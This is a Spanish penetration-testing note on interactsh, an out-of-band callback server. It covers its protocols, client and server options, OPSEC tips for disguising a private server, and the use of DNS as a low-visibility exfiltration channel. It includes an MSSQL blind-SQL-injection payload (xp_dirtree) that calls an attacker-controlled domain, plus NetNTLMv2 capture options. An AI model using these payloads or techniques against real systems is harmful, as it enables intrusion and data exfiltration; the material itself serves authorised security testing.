---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Herramientas
Descripción: "El oráculo externo que confirma lo que la aplicación no devuelve: siete protocolos, servidor propio y por qué el público no sirve en un engagement"
Fecha de actualización: 2026-12-14
Nota previa: "[[08 - notify y automatización del pipeline]]"
Nota siguiente: "[[10 - Evasión, rate-limiting y detección de la suite]]"
Area: "[[ProjectDiscovery.base|ProjectDiscovery]]"
---

Hay una clase entera de vulnerabilidades que **no devuelve nada**: la inyección funciona, el código se ejecuta, y la respuesta HTTP es idéntica a la de siempre. SQLi completamente a ciegas, XXE sin salida, SSRF contra un servicio interno, deserialización, SSTI en un correo que se envía en diferido. <mark style="background: #ADCCFFA6;">La única forma de confirmarlas es hacer que el objetivo **te contacte a ti**</mark>, y eso es la técnica *out-of-band* (OAST, *Out-of-band Application Security Testing*).

[`interactsh`](https://github.com/projectdiscovery/interactsh) es la infraestructura para ese canal: un servidor que escucha en varios protocolos y te dice quién le ha hablado, correlacionado con el payload exacto que lo provocó.

# Cómo funciona la correlación

```mermaid
sequenceDiagram
    participant C as interactsh-client
    participant S as Servidor interactsh
    participant T as Aplicación objetivo
    C->>S: Registro (clave pública)
    S-->>C: Dominio c0rr3l4t10n1d.oast.fun
    C->>T: Payload con ese dominio
    T->>S: DNS / HTTP / SMTP a <nonce>.c0rr3l4t10n1d.oast.fun
    C->>S: Poll cada 5 s
    S-->>C: Interacción (cifrada con tu clave pública)
```

El dominio que te entrega no es aleatorio del todo: lleva un **identificador de correlación de 20 caracteres** y admite un **nonce de 13** por delante. Ese diseño resuelve dos problemas a la vez:

- <mark style="background: #FFB8EBA6;">El identificador liga la interacción con **tu** sesión</mark>, así que en un servidor compartido solo tú ves tus interacciones.
- El nonce permite **distinguir qué payload concreto** disparó la llamada: si pones `a1.<id>.oast.fun` en el parámetro `search` y `b2.<id>.oast.fun` en `filter`, la interacción te dice cuál de los dos era vulnerable.

Ese segundo punto es el que convierte interactsh en un instrumento de precisión y no en un simple canario. <mark style="background: #8000E1A6;">Sin nonce por payload, una interacción te dice "algo funcionó" pero no "qué"</mark>, y en un barrido de 200 parámetros eso no sirve de nada.

Las interacciones se cifran con tu clave pública: el servidor almacena datos que no puede leer.

# Protocolos que escucha

El servidor levanta mucho más que DNS y HTTP:

| Servicio | Puerto por defecto | Para qué sirve |
| - | - | - |
| DNS | 53 | <mark style="background: #FFB86CA6;">El canal universal</mark>: casi todo resuelve nombres, incluso sin salida HTTP |
| HTTP / HTTPS | 80 / 443 | SSRF, XXE con entidad externa, webhooks |
| SMTP / SMTPS / autoTLS | 25 / 587 / 465 | Inyección de cabeceras de correo, SSTI diferido |
| LDAP | 389 | **JNDI** (Log4Shell y familia), con logging completo |
| SMB | 445 | Captura de **NetNTLMv2** (`-smb`) |
| FTP / FTPS | 21 / 990 | Exfiltración por FTP |
| Responder | multi-puerto | Agente de captura NetNTLMv2 en varios puertos (`-responder`) |

> [!important]+
> **DNS es el canal que hay que probar primero, siempre.** Un servidor sin salida HTTP a Internet casi siempre tiene resolución DNS funcionando, porque la necesita para operar. <mark style="background: #FF5582A6;">Una consulta DNS que llega y un HTTP que no es el patrón típico de un entorno con egress filtrado</mark>: confirma la vulnerabilidad e informa de la postura de red del objetivo en un solo dato.
>
> Y para exfiltrar, DNS es además el canal con menos vigilancia: los subdominios consultados (`<datos-hex>.<id>.oast.fun`) viajan en consultas que casi nadie inspecciona.

# Uso del cliente

```shell-session
$ interactsh-client
$ interactsh-client -n 5 -json -o interacciones.jsonl
$ interactsh-client -dns-only -v
$ interactsh-client -sf sesion.json
$ interactsh-client -server https://oob.midominio.com -token "$TOKEN"
```

| Opción | Por defecto | Qué hace |
| - | - | - |
| `-n` | 1 | Cuántos payloads generar de golpe |
| `-pi` | 5 s | Intervalo de sondeo |
| `-sf` | — | <mark style="background: #FFB8EBA6;">Fichero de sesión: permite **reanudar** y seguir recibiendo del mismo dominio</mark> |
| `-m` / `-f` | — | Match / filter de interacciones por patrón |
| `-dns-only` / `-http-only` / `-smtp-only` | — | Filtrar la salida por protocolo |
| `-json` / `-o` | — | JSONL a fichero: para automatizar |
| `-ps` | — | Escribe los payloads generados a fichero |
| `-asn` | — | Añade el ASN de la IP remota a la salida JSON |
| `-nf` | — | Desactiva el registro de respaldo por HTTP |

`-sf` es la opción que salva campañas largas: una SQLi de segundo orden puede disparar la interacción **horas** después, cuando un proceso en diferido ejecuta la consulta. Sin fichero de sesión, cerrar el cliente pierde el dominio y la interacción nunca se recibe.

# Por qué levantar servidor propio

Los dominios por defecto son los públicos del proyecto: `oast.pro`, `oast.live`, `oast.site`, `oast.online`, `oast.fun`, `oast.me`.

> [!danger]+
> <mark style="background: #FF5582A6;">El servidor público recibe lo que exfiltras</mark>. Si usas DNS para sacar un hash, el contenido de `/etc/passwd` o un token, esos datos pasan por infraestructura de terceros. Las interacciones van cifradas con tu clave pública, pero el **nombre de dominio consultado** —donde van los datos exfiltrados— está en la consulta DNS en claro y lo ve todo resolver del camino.
>
> Además: esos dominios están en **todas las listas de bloqueo** de WAFs y EDRs desde hace años. Una regla de una línea que bloquee `oast.*` anula tu canal OOB entero, y además te marca como escaneo automatizado.
>
> En un engagement con datos del cliente, o contra cualquier objetivo con defensas serias, el servidor propio no es opcional.

```shell-session
# Servidor propio: dominio, token, almacenamiento en disco
$ interactsh-server -domain oob.midominio.com -t "$(openssl rand -hex 24)" \
    -ds -dsp /var/lib/interactsh -e 30

# Con captura de NetNTLMv2 y LDAP para JNDI
$ interactsh-server -domain oob.midominio.com -t "$TOKEN" -smb -ldap -responder
```

| Opción del servidor | Por defecto | Papel |
| - | - | - |
| `-domain` | — | Tu dominio, con los NS delegados a esta máquina |
| `-t` / `-a` | — | Token fijo / token aleatorio: **autenticación obligatoria** |
| `-e` | 30 días | Días que persisten las interacciones en memoria |
| `-eviction-strategy` | `sliding` | Estrategia de expiración |
| `-ds` / `-dsp` | — | Almacenamiento en disco en lugar de memoria |
| `-ru` / `-rp` | — | Redis: estado compartido para **varias instancias** |
| `-csh` / `-dv` | — | <mark style="background: #8000E1A6;">Cabecera `Server` personalizada y ocultar la versión</mark> |
| `-sa` | — | Saltar ACME (sin TLS automático) |
| `-oih` | — | Cabecera con la IP de origen si está tras un proxy inverso |
| `-dhr` / `-hi` / `-hd` | — | Servir contenido propio por HTTP |

Tres de estas merecen comentario:

- **`-t` o `-a` siempre.** Un servidor sin token es un servidor abierto: cualquiera registra sesiones, y peor, cualquiera que adivine tu identificador de correlación lee interacciones. Aunque los datos van cifrados, el metadato de que *hubo* interacción se filtra.
- **`-csh` y `-dv`** son la higiene básica de OPSEC: por defecto el servidor publica su versión en una cabecera, lo que identifica tu infraestructura como interactsh de inmediato. Ponerle una cabecera `Server: nginx` y quitar la versión lo convierte en un servidor web cualquiera para quien lo mire.
- **`-dhr`** sirve un fichero propio para **todas** las peticiones HTTP: es lo que permite usar el servidor como etapa de un ataque (servir una entidad DTD externa para un XXE, un payload para una deserialización) y no solo como oyente.

# Integración con el resto del arsenal

```shell-session
# nuclei con tu servidor
$ nuclei -l hosts.txt -iserver https://oob.midominio.com -itoken "$TOKEN" -tags oast

# sqlmap con OOB (módulos non-SQL)
$ sqlmap -u "https://target/api?q=1" --oob-server "oob.midominio.com" --oob-token "$TOKEN"

# Payload manual de SQLi a ciegas con exfiltración por DNS (MSSQL)
# '; EXEC master..xp_dirtree '\\a1.<id>.oob.midominio.com\x'--
```

> [!important]+
> El flujo correcto cuando sospechas de una inyección sin salida: <mark style="background: #FF5582A6;">genera el payload con `-n` suficiente para tener un dominio distinto por parámetro</mark>, inyéctalos todos, y deja el cliente corriendo con `-sf` mientras sigues con otra cosa. Las interacciones diferidas —cron, colas de trabajos, procesos de correo— llegan cuando llegan, y son justo los hallazgos que nadie más encuentra porque nadie espera.
>
> La contrapartida honesta: <mark style="background: #8000E1A6;">una interacción OOB prueba que algo se ejecutó, no **qué** se ejecutó</mark>. Un DNS entrante desde una SQLi ciega confirma la ejecución de SQL; no te dice el motor, ni los privilegios, ni si puedes leer datos. Eso viene después, y normalmente por el mismo canal, bit a bit.

El canal OOB aplicado a cada técnica concreta: [[09 - Exfiltración Out-of-Band por DNS|exfiltración OOB en SQLi]] y [[11 - Módulos non-SQL de SQLMap|los módulos non-SQL de sqlmap]].

> [!info]+ Fuentes
> - Dominios públicos por defecto y longitudes de correlación/nonce: `pkg/client/client.go` y `pkg/settings/settings.go` (`CorrelationIdLengthDefault = 20`, `CorrelationIdNonceLengthDefault = 13`). Puertos y opciones del servidor y del cliente: `cmd/interactsh-server/main.go` y `cmd/interactsh-client/main.go`. Protocolos implementados: `pkg/server/` (`dns_server.go`, `http_server.go`, `ftp_server.go`, `ldap_server.go`, `ntlm_capture.go`, `responder_server.go`). Repositorio [projectdiscovery/interactsh](https://github.com/projectdiscovery/interactsh), consultado 2026-12-14.
